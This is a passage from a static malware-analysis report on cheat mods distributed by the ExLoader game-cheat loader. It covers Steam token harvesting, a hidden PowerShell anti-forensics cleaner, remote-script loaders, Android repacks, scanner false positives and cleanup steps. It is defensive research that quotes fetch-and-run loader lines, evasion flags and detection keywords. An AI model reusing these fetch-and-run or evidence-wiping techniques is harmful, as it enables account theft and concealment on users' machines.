Apart from the script, the decrypted strings include a VK profile link and nothing else outside the game: no webhooks, upload URLs or credential paths.

### 4. MayrrX64 handles Steam login tokens

**Verdict: riskware (handles your Steam login tokens; anti-forensics).** I found no code that sends them anywhere.

| Artifact | SHA-256 |
|---|---|
| Package `322_1789650973_BETA__x86_x64___Chromium___64_bit_binaries.dat` | `5387a3d1a61ac11da3d2671edac98b5e6e95941542cc5eee21d1ba21606ebc89` |
| Decrypted DLL | `0c67d4ea2a00e200064a2225d9cb086338fc350c93e16813b18adbd9d5cba038` |

MayrrX64 is a Garry's Mod (x86-64 branch) cheat with an in-game **account switcher**. Its strings describe it:

```
Signs in with a Steam refresh token instead of a password.
[AS] token vault: picked up Steam's cached token for '%s'
\config\loginusers.vdf  \config\local.vdf  \Steam\config\local.vdf
# mayrrX64 Steam refresh tokens - account<TAB>steamid64<TAB>DPAPI blob (hex)
```

It reads the refresh tokens Steam caches in `local.vdf`, which grant access to your account without a password, and stores them in its own file, protected with `CryptProtectData` (DPAPI, imported from `crypt32.dll`). The DLL imports no network libraries, and I found no networking code beyond the Steam client interfaces it calls inside the game. That's consistent with a local account switcher, not a stealer. Still, a cheat DLL now keeps a copy of your Steam login tokens, and any later update or malware that reads that file gets your account.

It also has a "Data cleaner". After the game exits, it starts a hidden PowerShell (`-NoLogo -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand`, script at file offset `0x35e400` in the DLL). The script waits for the game's PID, then:

- deletes Garry's Mod's `cl.db`/`mn.db` (and their `-journal`/`-wal`/`-shm`) and `.dmp`/`.mdmp` crash dumps;
- renames `*.dll` in one game folder to `*.dll.disabled`;
- sets creation, access and write times on selected game files and folders to a random date **150–900 days in the past**.

That's aimed at server-side anti-cheat evidence in the game folder, not at your documents. Defender flags the decrypted DLL as `Trojan:Win32/Wacatac.B!ml`, a machine-learning verdict.

### 5. HPP v4 licence check

**Verdict: riskware (sends a hardware identifier to a third party).**

HPP v4 (CS 1.6, DLL SHA-256 `721ceefdbc73e9f9f3f15711489e2a43f7737bc0dd70ed6f01c8f284bc1b158d`) imports WinINet plus `GetUserNameA`, `GetCurrentHwProfileA` and CryptoAPI hashing. Around file offset `0x116bac`:

```
pushad[.]su   GET   User-Agent: License   c:\
/WebPanel/gate.php?day=   license-success-ok-   gate.php?serial=   check.php?serial=
```

It's programmed to hash identifiers from your PC into a serial and check it against the vendor's panel at `pushad[.]su`. That's ordinary for a paid cheat. Here, though, it's served by a third-party loader, so your hardware ID goes to a server neither you nor ExLoader controls. Defender blocked the decrypted file as `Trojan:Win32/Tiggre!rfn` before Ghidra could load it, so I didn't trace whether the crack bypasses this check.

### 6. BaffClient had a logger; someone patched it out

**Verdict: no malware found in the served build.**

BaffClient (Rust legacy, devblog 236; package `172_1758983180__PirateClient___236_devblog.dat`, DLL SHA-256 `f1c339c66b7769a7af22db076dcffd8d15efe2c3f166885234e1b2cb1293585f`) contains pieces of a Discord webhook message:

```
Mozilla/5.0 … &avatar_url= … , :man_detective:IP:
```

Following the code (virtual addresses at image base `0x180000000`):

- `0x18005e0b0` is a small HTTP GET helper: `InternetOpenA("Mozilla/5.0")` → `InternetOpenUrlA(url)` → `InternetReadFile`. I found no direct `call` to it.
- `0x18005e620` calls `GetUserNameA` at `0x18005e654`. Then come **8,284 bytes of `0x90` (NOP)**, up to `0x1800606b6`. There's one more 353-byte NOP run at `0x180060952`. Compiler padding never looks like this.
- The `&avatar_url=` and `IP:` strings at `0x1801b4438` have no references left.

The original BaffClient sent your Windows user name and IP to a webhook. In the build ExLoader serves, that code has been NOP'd out. Whoever repacked it removed the logger but left its strings behind.

### 7. What I couldn't see into

**Verdict: undetermined.** Not evidence of malware, but I can't call them clean.

| Mod | File | SHA-256 | Why |
|---|---|---|---|
| Ext/Int. XONE (104, "advert") | Launcher EXE | `3ecd6adba0e3118986633679bc68b0154b013c511c0c87b7182a7e8119e53d15` | Code sections are virtual (raw size 0, unpacked at runtime). Imports `URLDownloadToFileA`, WinHTTP, `ShellExecuteExA`, registry writes and `AdjustTokenPrivileges`, but no readable URLs. |
| Ext. XONE Free (126) | `Launcher.exe` (xone[.]fun) | `330c539dc1b38f19aa3f3df801d6594f660067f498d650dc282393fcb44e577f` | Same protector (`.xo0`/`.xo1`/`.xo2` sections), almost no visible imports. |
| NAIM Free (154) | `naim.exe` (112 MB) | `93d4471cccc07893caa06eedd9eb4c19ada716e8acfb878c959be82945c9bb67` | Themida. Talks to `api.neuralaim[.]ru`. |
| Celestial 1.16.5 (111) | `natives/Celestial.dll` (65 MB) | `1f1b98f8e125340b5b639e3b0254eaca6380c60e686a785176034d228714317a` | Protected native library carrying the client logic. |

Both XONE launchers carry an Authenticode signature from a GlobalSign code-signing certificate issued to a Russian sole proprietor in Ryazan Oblast (I read the certificate; I didn't validate the chain), so they're probably the vendor's own launchers. A signature tells you who signed a file, not what it does. These are the files to look at again with dynamic analysis in a VM.

### 8. Code that arrives later

Some mods are clean in the package but fetch code from somewhere else when they run. Static analysis of the package can't vouch for that code.

- **Roblox "script" mods (24 mods, 64 files).** Every one is a one-line `loadstring(game:HttpGet("…"))()`. The URLs point to 46 × `raw.githubusercontent[.]com`, 5 × `pastebin[.]com` and a scattering of `api.luarmor[.]net`, `gitlab[.]com`, `zaphub[.]xyz`, `scripts.sorinservice[.]online`, `api.junkie-development[.]de`, `files.vapevoidware[.]xyz`, `paste[.]ee`, a `gist` and a `bit[.]ly` link. Whoever controls those repositories controls what runs the next time you click the mod, inside an executor with file-system access. I followed those links in the [second pass](#roblox-scripts).
- **Xeno** (`Xeno.dll` `6a697588…ba4a`) downloads its Roblox offsets from `xeno-now.pages[.]dev/ep.zst.enc`, with `pastebin[.]com/raw/…` as a fallback, and runs a local web server on `localhost`. The `CurrentVersion\Run` string in `XenoUI.dll` belongs to an optional "start automatically" setting. **Solara** is a Rust executor with no hard-coded remote hosts.
- **Lua HTTP APIs.** Fatality, RazeHack, RaweTrip (libcurl), WarframeHelper (Pluto) and Heaven-hook give their Lua scripts an HTTP or DNS API. I decompiled the WinINet/WinHTTP callers in Fatality (`FUN_10657000`) and RazeHack (`FUN_1021bbd0`). Both build requests from a script-supplied object and return the response to a Lua callback. Heaven-hook also exposes `get_hwid`, `get_mac_address`, `get_disk_serial`, `get_username` and `get_computername` to scripts. The cheats themselves don't send anything, but any Lua script you load can.
- **YeahNOT** ships two versions. The "OriginalLauncher" (.NET, `0c4b8348…e9b0`) downloads `hxxp://yeahnot[.]ru/files/fstub.dll` when it runs.
- **Minecraft launcher profiles.** Aristois, Impact and one Inertia version are only JSON profiles. The client JAR comes at launch from `maven.aristois[.]net`, Impact's GitHub releases or `inertiaclient[.]com`, alongside Mojang, Fabric and Maven Central libraries.
- **Oxware** (CS 1.6, [open source](https://github.com/oxiKKK/oxware)) looks up your public IP from `api.ipify[.]org`, `ipinfo[.]io` and `myexternalip[.]com`. It makes GET requests only; I found no upload.

### 9. Second pass: remote scripts, obfuscated clients, Android packages

After the first version of this report I went back for the parts I'd listed as not done.

#### Roblox scripts

Of the 24 Roblox mods' loaders, 23 point at live script URLs; Toilet Tower Defense's package (retried successfully) points at a GitHub script that now returns 404. I followed every URL the loaders fetch, then every URL those scripts fetch in turn, four levels deep: **206 URLs**, downloaded as text on 26 December 2026 with the user agent `Roblox/WinInet` and never run.

| Result | Scripts |
|---|---:|
| Dead (404 or host gone) | 60 |
| Readable source | 83 |
| Luarmor (real script served per user key) | 17 |
| MoonSec | 13 |
| WeAreDevs obfuscator | 8 |
| Luraph | 6 |
| IronBrew, Nexus, Zero Security and custom VMs | 18 |
| An HTML page instead of a script | 1 |

- **The readable scripts are clean.** No Discord webhooks, no IP lookups, no `.ROBLOSECURITY` access, and no mailbox, gifting or trading calls that could move your items to someone else. Only two send anything: the Grand Piece Online script posts fruit-spawn alerts to a webhook **you** type in, and CMD-X's usage ping is commented out. The key-system hubs (Panda Development, wings[.]ac) read an executor HWID for their licence keys.
- **The obfuscated ones are undetermined.** Luarmor loaders fetch the real script from Luarmor's server for each user key, so there's nothing to read. For the WeAreDevs obfuscator I wrote a static decoder for its string table. It recovers the global API names each script touches (none of them uses `request`, `http_request` or `HttpPost`), but the literals are encrypted a second time inside its VM, so URLs stay hidden.
- **The pet and item games are the ones to worry about, and all of them are obfuscated:** Pet Simulator 99, Adopt Me, Grow a Garden, Steal a Brainrot, Murder Mystery and Plants vs Brainrots. Scripts that quietly mail or trade your pets to someone else are a common scam in exactly these games. I can't rule that out for these scripts.

#### Obfuscated Minecraft clients

| Client | What I found |
|---|---|
| **Fluger** (1.16.5) | A cracked build: its launcher's title reads "FlugerClient [CRACK] by itskekoff". Strings are plain. The only network call is a GET to `hxxp://80.242.58[.]5/list` for event timers on the FunTime and ReallyWorld servers. It also ships a packed 13 MB `natives/native-image.dll` (`aed1ca09b38ae85622938a9faec0f0d02d03e20eaff911e3b5b67d322eff6457`, only export `JNI_OnLoad`). Nothing in the client loads it by name; it's probably the original client's protection, left behind by the crack. That DLL is undetermined. |
| **VenusWare** (1.16.5) | Strings are plain. Has a "self-destruct" module: it turns off every module, stops Discord presence, sets the hidden attribute on its own `venusfr` and `baritone` folders under `%APPDATA%\.tlauncher\legacy\Minecraft\game`, rewrites the account name after `Setting user:` in the game's `.log` and `.log.gz` files, and tells you a chat code that brings it back. A panic button runs `taskkill /F /IM java.exe`, which kills every Java program, not just Minecraft. This hides the cheat from a screenshare check but stays inside its own folders and the game logs. |
| **NightX** (1.8.9) | A LiquidBounce-family client with plain strings. It reads session tokens only in its account switcher, and downloads pictures, configs and donor lists from `nattogreatapi.pages[.]dev`. It turns off TLS certificate checks for those downloads. |
| **Inertia** (1.12.2, 1.16.5) | A commercial client. Each string is XOR-encrypted with its own key, which I decoded. Every endpoint is `inertiaclient[.]com`, TheAltening, MCLeaks, Mojang or crafatar. A login hook posts to `auth.mcleaks[.]net/v1/joinserver`, but only while an MCLeaks alt is active, and it sends that MCLeaks session, not your token. Your CPU ID, PC name, Windows user and OS name are hashed into a local key that encrypts the saved alt list (`Alts.json`); they're not sent. It downloads ViaVersion jars and note-block songs from its own site. |
| **CatLean** (1.21.x) | Strings are DES-encrypted by Zelix KlassMaster. I tried to derive the keys statically and couldn't: each class's key goes through a shared, stateful key graph (a hash map filled by about 60,000 lines of generated code and a permutation table that changes as classes load), so only running the class initializers would recover them. The code around the strings is readable. In the 1.21.11 build one class talks to CatLean's server: on each tick it POSTs your Minecraft user name, and it GETs a JSON list of names, which it compares with Base64-encoded names of players near you. That's a "this player uses CatLean too" marker. It never calls the session's access-token method, and no other class sends data. The bundled `MediaPlayerInfo.dll` is an open-source media-controls library. The server address is undetermined. |

#### Android packages

I downloaded and decrypted all 12 APKs (one only after a retry). They use the same encryption as the Windows packages. I parsed each manifest, the dex string tables and the native libraries' strings, and read the signing certificate, all with my own standard-library code. I didn't decompile them.

| Mod | Package | Signed by | Notes |
|---|---|---|---|
| Geometry Dash (full, Lite, World, SubZero, Meltdown) | `com.robtopx.*` | Generic "A1 / Lazyland" key, not RobTop's | Repacks. The full version has no ad SDKs; the free ones keep theirs. |
| Null's Brawl Stars | `daniillnull.nulls.brawlstars` | Its developer (`daniillnull`) | Private-server client. |
| Null's Clash of Clans | `nullsclash.night.rel` | Its developer (`daniillnull`) | Private-server client, same developer. |
| StandBox | `com.MobileSimulated.caseforst` | `appda[.]ru` (an APK site) | Fan-made Standoff 2 case simulator with Yandex ads. |
| StandChillow, StandKnife, Standleo | `com.Chillow.*`, `com.neshurick.*`, `com.th3project.*` | Their developers | Fan-made Unity games. The microphone permission is for voice chat (Vivox in Standleo). |
| Toca Boca | `com.tocaboca.tocalifeworld` | — | Repack; its build notes point at the modder's phone (`/storage/emulated/0/#Cheats/Toca World.apk`). |

None of them declares an accessibility service, a device-admin receiver, SMS permissions or permission to install other apps, and none has a hard-coded webhook or Telegram bot. The permissions fit the apps. The "Standoff 2" entries are fan games, not modified Standoff 2. The repacks can't be compared with official builds, and the Unity and native game code wasn't reviewed.

---

## Things that looked bad but weren't

Keyword scanners will flag a lot of this catalog. These were the hits I checked and threw out:

| Hit | Where | What it really is |
|---|---|---|
| `Clipper` (clipboard hijacker) | DuneCore, Vantix, ExHack, Claude's External, ProjectLocker, most ImGui cheats | `ImGuiListClipper`, Dear ImGui's list-virtualisation helper |
| `monero` (miner) | Enigma V3, Sikira | Simple Icons/Font Awesome brand-name list embedded with an icon font |
| `RandomX`, `AccessToken`, `Clipper` | Gamesense/Skeet crack | A JSON map of Windows API names (`Dns_GetRandomXid`, `GetClipboardAccessToken`, `IWICImagingFactory_CreateBitmapClipper_Proxy`) used by the crack's import resolver |
| `randomX` | Night DLC `Rotate.class` | A variable name in the aim-rotation code |
| `pushover[.]net` | Gamesense/Skeet crack | Gamesense's Lua `pushover` library |
| `SSFn` (Steam sentry file) | RaweTrip, XONE Free, Inertia, eVOL textures | Random bytes in compressed data or obfuscated class names (`inertia/hzrU.sSFn`) |
| `keylog` | Sikira, Solara, OpenSSL builds | Menu text (`keylogeboy`), Rust std, and OpenSSL's `SSLKEYLOGFILE` support |
| `Local State` (Chrome key file) | N3NY000 Menu | Lua UI code: `local state=ui.state(…)` |
| `\Startup\` (persistence) | Legacy Launcher `LL.exe` | MSVC CRT source paths (`appcrt\startup\argv_parsing.cpp`) |
| `Start Menu\Programs\Startup` | Legacy Launcher | `me.cortex.jarscanner`, a **scanner** for the Fractureiser Minecraft malware, checking for its persistence |
| `Stealer` | Fluger, Nightix configs | Minecraft "ChestStealer" modules |
| `ngrok`, `trycloudflare`, `Opera Software` | Fluger, Legacy Launcher | Mozilla's public-suffix list |
| `accessToken` | Every Minecraft client | Mojang/Microsoft login libraries (authlib, MinecraftAuth, OpenAuth); clients need a session to join servers |
| `ipinfo[.]io`, `getAccessToken` | LiquidBounce, Wurst | LiquidBounce's IP panel and alt manager, Wurst's Microsoft login manager; both open source |

## Checks against official releases

Where the upstream project publishes release files, I compared hashes. Only hashes and public release metadata were fetched.

| Client | Served by ExLoader | Byte-identical to an official release |
|---|---:|---:|
| BleachHack | 13 | 13 (GitHub `BleachDev/BleachHack` 1.2.6) |
| ThunderHack | 1 | 1 |
| FDPClient | 1 | 1 (b18) |
| Lambda | 3 | 1 (others not published with digests) |

I couldn't find hashable official files for Wurst, Meteor and LiquidBounce: Wurst and LiquidBounce don't attach JARs to their GitHub releases, and Modrinth doesn't host hacked clients. The bytecode scan found nothing outside their documented features.

All **65** files ExLoader mirrors from other projects (Prism Launcher, Minecraft mods such as Sodium and Baritone, and similar) match upstream: 63 byte-for-byte, and 2 Prism Launcher archives repacked from ZIP to tar.xz with identical contents (32 files, same hashes).

---

## Antivirus, sandbox and hash results

### Defender on decrypted modules

The encrypted packages don't trigger Microsoft Defender. Decrypted copies of three did:

| File | Defender name | My read |
|---|---|---|
| MayrrX64 DLL (`0c67d4ea…a038`) | `Trojan:Win32/Wacatac.B!ml` | ML verdict; see [#4](#4-mayrrx64-handles-steam-login-tokens) |
| Gamesense/Skeet crack `skeet.dll` (`6a881539…6ade`) | `Trojan:Win32/Fragtor!MTB` | Generic; the crack plus a classic `CreateRemoteThread` + `LoadLibrary` injector (`steam.exe`, `4af73811…75da`) |
| HPP v4 DLL (`721ceefd…158d`) | `Trojan:Win32/Tiggre!rfn` | Generic; see [#5](#5-hpp-v4-licence-check) |

Generic and ML detections on cracked cheats are common and don't by themselves mean a RAT. They also don't mean the file is safe.

### Public sandbox and hash results for the loader

I searched for the hashes; nothing was uploaded.

- **The installer hash** (`12c75802…`) appears as `ExLoader_Installer.exe`, 15.8 MB, in a third-party GitHub release ([droxxsft/23](https://github.com/droxxsft/23/releases/tag/hbnm%C3%B6), dated 2026-12-03). That copy is byte-identical to mine.
- **`ExLoader.exe` and the SharkHack DLL** got no search hits. That only means nothing indexed them. It is not a clean VirusTotal verdict, which I couldn't query this way.
- **ANY.RUN, 2025 and 2026 installer runs** ([2026](https://any.run/report/8b6cfa5859803acb651d6a3538bbbea4f0f8b7297b628232e51c6d681aff952a/5b3ac2a3-f511-4744-a97e-d3fdbe5e3370), [2025](https://any.run/report/75243dbdd7668c07417eb463d1b4f24d8ff4781b6d5aa0522afb2509b920cf9c/71651349-c732-4dde-88a3-2ef91fafbf8a)) show Defender exclusions through PowerShell and external-IP lookups, matching the code. One run has a heuristic tag, "looks like stealing of personal data". That's a behaviour guess, not a signature, and it fits the device-info and IP collection described above. The odd executable names in those runs (`sendingoptionbelow.exe`, `tipscheaperreviews.exe`, `cleanupcontrolyoutusage.exe`) look like ExLoader's name randomisation, though I haven't confirmed that.
- **ANY.RUN njRAT report** ([2021](https://any.run/report/7ec59d26fc48ff143c46aea4948a32e1b06e901e4e50e12a147f6cb12217974c/fc105be7-3969-451c-92c3-b0079446072b)): a file called `ExLoader.exe` from July 2021 on 32-bit Windows 7. It dropped `server.exe` and `video.exe` and triggered njRAT C2 signatures. It shares nothing with the current build, which is a Flutter app with different hashes. It could be a fake that borrowed the name. Whatever it is, it isn't evidence about the current loader.
- Gridinsoft's online scanner listed no threats for the hash it had.

## Limits

- **Static only.** "Programmed to" is not "observed". I traced what the code is written to do. I didn't observe what a real session sends, what the server returns, whether a Defender exclusion takes effect, whether a licence server answers, or what packed code does once unpacked.
- **One snapshot.** Loader 4.0.69+3386 and the packages its catalog served on 26 December 2026. The server can change any package at any time without the loader changing, and the loader will run whatever it gets, as admin.
- **Indirect calls.** Dart dispatch and C++ virtual calls aren't all resolved. In SharkHack I classified indirect calls by the decoded names around them and reviewed every function that decrypts a string.
- **Packed and protected code** ([#7](#7-what-i-couldnt-see-into)) is undetermined, not clean. So are CatLean's DES-encrypted strings and Fluger's packed `native-image.dll` ([#9](#obfuscated-minecraft-clients)).
- **Remote code** ([#8](#8-code-that-arrives-later)) is a moving target. I read the Roblox scripts as they were on 26 December 2026; 62 of them are obfuscated and undetermined, and any of them can change tomorrow. Lua scripts for the CS cheats and libraries Minecraft fetches at launch weren't followed.
- **Not analysed:** DoomsDay's main JAR (404 for all 12 versions), Enigma V3's Dota 2 build (404), and the njRAT-tagged 2021 `ExLoader.exe` mentioned in the sandbox results. The APKs were checked from their manifests, strings and signers, not decompiled.
- Hash lookups only cover what upstream publishes. A non-match means "couldn't verify", not "modified".

## If you already ran it

**The loader, whatever mod you used:**

1. Open **Windows Security → Virus & threat protection → Manage settings → Exclusions** and remove anything you didn't add yourself.
2. Check installed programs and your browser's homepage and search engine for bundled offers (Opera, Yandex, Avast).
3. Uninstall ExLoader and delete `%APPDATA%\com.swiftsoft` and any `C:\<CheatName>` folders it created (for example `C:\SharkHack`).
4. Treat your Steam account as linked to cheat use. The loader reports your Steam ID on launch, and games may ban cheat users.
5. If you're investigating rather than cleaning up, collect logs first. The Eraser feature can remove Prefetch, event-log and SRUM traces.

**Specific mods:**

- **Celestial 1.12.2:** the webhooks were already deleted when I checked, but older runs may have reported your IP, Windows user name and PC name. Delete `%APPDATA%\Calestial_1.12.2` if you don't use it.
- **Extender:** delete `%USERPROFILE%\AppData\Local\msi\drivers\EneIo64.sys`, and search your drive for `kernel_arch-*.sys` and delete those too. Check for leftover driver services with `sc query type= driver` and remove any you don't recognise. Turn on *Memory integrity* (Windows Security → Device security → Core isolation) and the *Microsoft Vulnerable Driver Blocklist*.
- **Night DLC / Nightix:** if you used its self-destruct, whatever was in your Recycle Bin is gone. Check `%APPDATA%\Everything\Everything.ini` for added `exclude_folders` / `exclude_files` entries.
- **MayrrX64:** in Steam, use *Settings → Security → Deauthorize all devices* (or change your password) to invalidate cached refresh tokens, then delete the cheat's token file.
- **HPP v4:** nothing to clean. Assume the vendor has a serial derived from your hardware.

---

## Appendix: every mod

"Packages analysed" is decrypted packages out of package files listed, plus the number of extra components the mod pulls. "No malware found" covers only the analysed build.

| ID | Mod | Game | Delivered as | Packages analysed | Result |
|---:|---|---|---|---|---|
| 138 | AmongUsCosmetics | Among Us | DLL | 1/1 + 1 comp. | No malware found |
| 309 | ProjectOverLight | Among Us | DLL | 1/1 + 1 comp. | No malware found |
| 183 | SickoMenu | Among Us | DLL | 1/1 + 1 comp. | No malware found |
| 154 | NAIM Free | CS2, Apex Legends, CS:GO (legacy), CS: Source, CS 1.6, GTA V, Rust (legacy), Battlefield 4, CoD: Black Ops | shortcut + component | 1/1 + 2 comp. | **Undetermined**: Themida-packed ([#7](#7-what-i-couldnt-see-into)) |
| 187 | ProjectLocker | Battlefield 4 | EXE | 1/1 + 1 comp. | No malware found |
| 188 | SimpleHack | Battlefield 4 | EXE | 1/1 + 1 comp. | No malware found |
| 215 | Spankerfield | Battlefield 4 | DLL | 1/1 + 1 comp. | No malware found |
| 190 | Orion | Borderlands 3 | DLL | 1/1 + 1 comp. | No malware found |
| 232 | Null's Brawl Stars | Brawl Stars | Android APK | 1/1 | No malware indicators; private-server client ([#9](#android-packages)) |
| 116 | AimWarik | CS 1.6 | DLL | 1/1 + 1 comp. | No malware found |
| 117 | Dopamine | CS 1.6 | DLL | 2/2 + 1 comp. | No malware found |
| 90 | EVOL | CS 1.6 | DLL | 2/2 + 2 comp. | No malware found |
| 69 | HPP v4 | CS 1.6 | DLL | 2/2 | **Riskware**: sends a hardware serial to a licence server ([#5](#5-hpp-v4-licence-check)) |
| 105 | Midnight | GTA V, CS 1.6 | advert | 1/1 + 1 comp. | Data only (skin JSON) |
| 120 | Oxware | CS 1.6 | shortcut + component | 2/2 + 1 comp. | No malware found: open source; looks up public IP |
| 328 | DuneCore | CS2 | EXE | 1/1 + 2 comp. | No malware found |
| 177 | Enigma V3 | CS2, Dota 2 | DLL | 1/2 + 5 comp. | No malware found |
| 236 | ExHack | CS2 | DLL | 1/1 | No malware found |
| 126 | Ext. XONE Free | CS2 | EXE | 1/1 + 1 comp. | **Undetermined**: packed, signed vendor launcher ([#7](#7-what-i-couldnt-see-into)) |
| 104 | Ext/Int. XONE | CS2 | advert | 1/1 + 1 comp. | **Undetermined**: packed, signed vendor launcher ([#7](#7-what-i-couldnt-see-into)) |
| 122 | Osiris v2 | CS2 | DLL | 1/1 | No malware found |
| 241 | SharkHack | CS2 | DLL | 1/1 + 2 comp. | No malware found |
| 325 | Vantix Changer | CS2 | DLL | 1/1 + 1 comp. | No malware found |
| 242 | Bigcopypasta | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 304 | Claude's External | CS: Source | EXE | 1/1 + 1 comp. | No malware found |
| 98 | Cranium CS | CS: Source | DLL | 1/1 | No malware found |
| 164 | Epoximotion | CS: Source | DLL | 3/3 + 2 comp. | No malware found |
| 118 | GiftHook | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 119 | NDh | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 162 | UltraHook | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 79 | VisualsReborn | CS: Source | DLL | 1/1 | No malware found |
| 323 | ZHook | CS: Source | DLL | 1/1 + 1 comp. | No malware found |
| 80 | Aimware | CS:GO (legacy) | DLL | 2/2 | No malware found |
| 139 | Airflow Beta | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 91 | Alphen | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 7 | CSGOSimple | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 97 | cshSkins | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 298 | Evolve.xyz | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 2 | Extender | CS:GO (legacy) | DLL | 1/1 + 3 comp. | **Riskware**: vulnerable signed driver + unsigned physical-memory driver ([#2](#2-extender-ships-two-kernel-drivers)) |
| 36 | Fatality.win | CS:GO (legacy) | DLL | 1/1 | No malware found: Lua `http` API for scripts |
| 12 | FluidAim | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 237 | Gamesense/Skeet | CS:GO (legacy) | DLL | 1/1 + 2 comp. | No malware found: cracked build + LoadLibrary injector |
| 93 | ILikeFeet | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 82 | Luno Free | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 10 | Onetap v3 | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 114 | Onetap v4 | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found |
| 5 | Osiris | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 9 | Qo0 | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 39 | RaweTrip | CS:GO (legacy) | DLL | 1/1 + 1 comp. | No malware found: Lua `http` API for scripts |
| 100 | RyzeXTR | CS:GO (legacy) | DLL | 1/1 | No malware found |
| 68 | YeahNOT | CS:GO (legacy) | DLL | 2/2 | No malware found: original launcher fetches a DLL from the vendor ([#8](#8-code-that-arrives-later)) |
| 239 | Null's Clash Of Clans | Clash of Clans | Android APK | 1/1 | No malware indicators; private-server client ([#9](#android-packages)) |
| 135 | Cranium BO1 | CoD: Black Ops | DLL | 1/1 + 1 comp. | No malware found |
| 179 | D2JSR | Dota 2 | shortcut + component | 1/1 + 2 comp. | No malware found |
| 170 | Ext. D2Patcher | Dota 2 | EXE | 1/1 + 1 comp. | No malware found |
| 178 | Minify | Dota 2 | launch path + component | 1/1 + 2 comp. | No malware found |
| 66 | N3NY000 Menu | GTA V | EXE | 1/1 + 1 comp. | No malware found |
| 83 | YimMenuV2 (Enhanced) | GTA V | DLL | 2/2 + 2 comp. | No malware found |
| 250 | Chieftain.cc FREE | Garry's Mod | EXE | 1/1 + 1 comp. | No malware found |
| 313 | EoHack | Garry's Mod | DLL | 1/1 + 1 comp. | No malware found |
| 322 | MayrrX64 | Garry's Mod | DLL | 1/1 + 1 comp. | **Riskware**: reads Steam refresh tokens; hidden cleaner ([#4](#4-mayrrx64-handles-steam-login-tokens)) |
| 227 | Geometry Dash | Geometry Dash | Android APK | 1/1 | No malware indicators; repack re-signed by a third party ([#9](#android-packages)) |
| 228 | Geometry Dash Lite | Geometry Dash | Android APK | 1/1 | No malware indicators; repack re-signed by a third party ([#9](#android-packages)) |
| 231 | Geometry Dash Meltdown | Geometry Dash | Android APK | 1/1 | No malware indicators; repack re-signed by a third party ([#9](#android-packages)) |
| 230 | Geometry Dash SubZero | Geometry Dash | Android APK | 1/1 | No malware indicators; repack re-signed by a third party ([#9](#android-packages)) |
| 229 | Geometry Dash World | Geometry Dash | Android APK | 1/1 | No malware indicators; repack re-signed by a third party ([#9](#android-packages)) |
| 137 | Lak3DM | HL2: DM | DLL | 1/1 + 1 comp. | No malware found |
| 290 | Heaven-hook | L4D2 | DLL | 1/1 + 1 comp. | No malware found: Lua API exposes HWID/MAC/disk serial to scripts |
| 180 | L4D2Bot | L4D2 | DLL | 1/1 + 1 comp. | No malware found |
| 136 | Polonium | L4D2 | DLL | 1/1 + 1 comp. | No malware found |
| 311 | RazeHack | L4D2 | DLL | 1/1 + 1 comp. | No malware found: Lua `http` API for scripts |
| 141 | UwUHax | L4D2 | DLL | 1/1 + 1 comp. | No malware found |
| 158 | LethalMenu | Lethal Company | DLL | 7/7 + 1 comp. | No malware found |
| 326 | ObsidianInternal | Lethal Company | DLL | 1/1 + 1 comp. | No malware found |
| 176 | Project Apparatus | Lethal Company | DLL | 2/2 + 1 comp. | No malware found |
| 60 | Ares | Minecraft | Minecraft client | 4/4 + 7 comp. | No malware found |
| 57 | Aristois | Minecraft | Minecraft client | 40/40 + 8 comp. | Launcher profile only; client fetched from vendor Maven |
| 58 | BleachHack | Minecraft | Minecraft client | 13/13 + 7 comp. | No malware found: 13/13 byte-identical to official releases |
| 62 | Catalyst | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found |
| 243 | CatLean | Minecraft | Minecraft client | 4/4 + 11 comp. | No malware found in readable code; encrypted strings undetermined ([#9](#obfuscated-minecraft-clients)) |
| 111 | Celestial | Minecraft | launch path + component | 2/2 + 8 comp. | **Riskware**: 1.12.2 build reports PC name, Windows user and IP to Discord ([#1](#1-celestial-1122-reports-you-to-discord)) |
| 212 | DoomsDay | Minecraft | JAR | 0/12 + 9 comp. | Not analysed: main JAR returned 404 for all 12 versions; libraries clean |
| 63 | FDPClient | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found: identical to official release |
| 173 | Fluger | Minecraft | launch path + component | 1/1 + 8 comp. | No malware found; cracked build with an unused packed DLL ([#9](#obfuscated-minecraft-clients)) |
| 221 | Impact | Minecraft | Minecraft client | 8/8 + 6 comp. | Launcher profile only; client fetched from vendor GitHub |
| 67 | Inertia | Minecraft | Minecraft client | 5/5 + 6 comp. | No malware found; strings decoded, only vendor, alt-service and Mojang endpoints ([#9](#obfuscated-minecraft-clients)) |
| 76 | Lambda | Minecraft | Minecraft client | 3/3 + 13 comp. | No malware found |
| 61 | LiquidBounce | Minecraft | Minecraft client | 15/15 + 32 comp. | No malware found |
| 59 | Meteor | Minecraft | Minecraft client | 20/20 + 61 comp. | No malware found |
| 289 | Night DLC/Nightix | Minecraft | launch path + component | 3/4 + 16 comp. | **Riskware**: hidden PowerShell cleaner empties the Recycle Bin ([#3](#3-night-dlc--nightix-self-destruct-empties-your-recycle-bin)) |
| 296 | NightX-Client | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found ([#9](#obfuscated-minecraft-clients)) |
| 73 | Paragon | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found |
| 295 | Raven B++ | Minecraft | Minecraft client | 1/1 + 7 comp. | No malware found |
| 156 | ThunderHack | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found: identical to official release |
| 70 | TrollHack | Minecraft | Minecraft client | 1/1 + 6 comp. | No malware found |
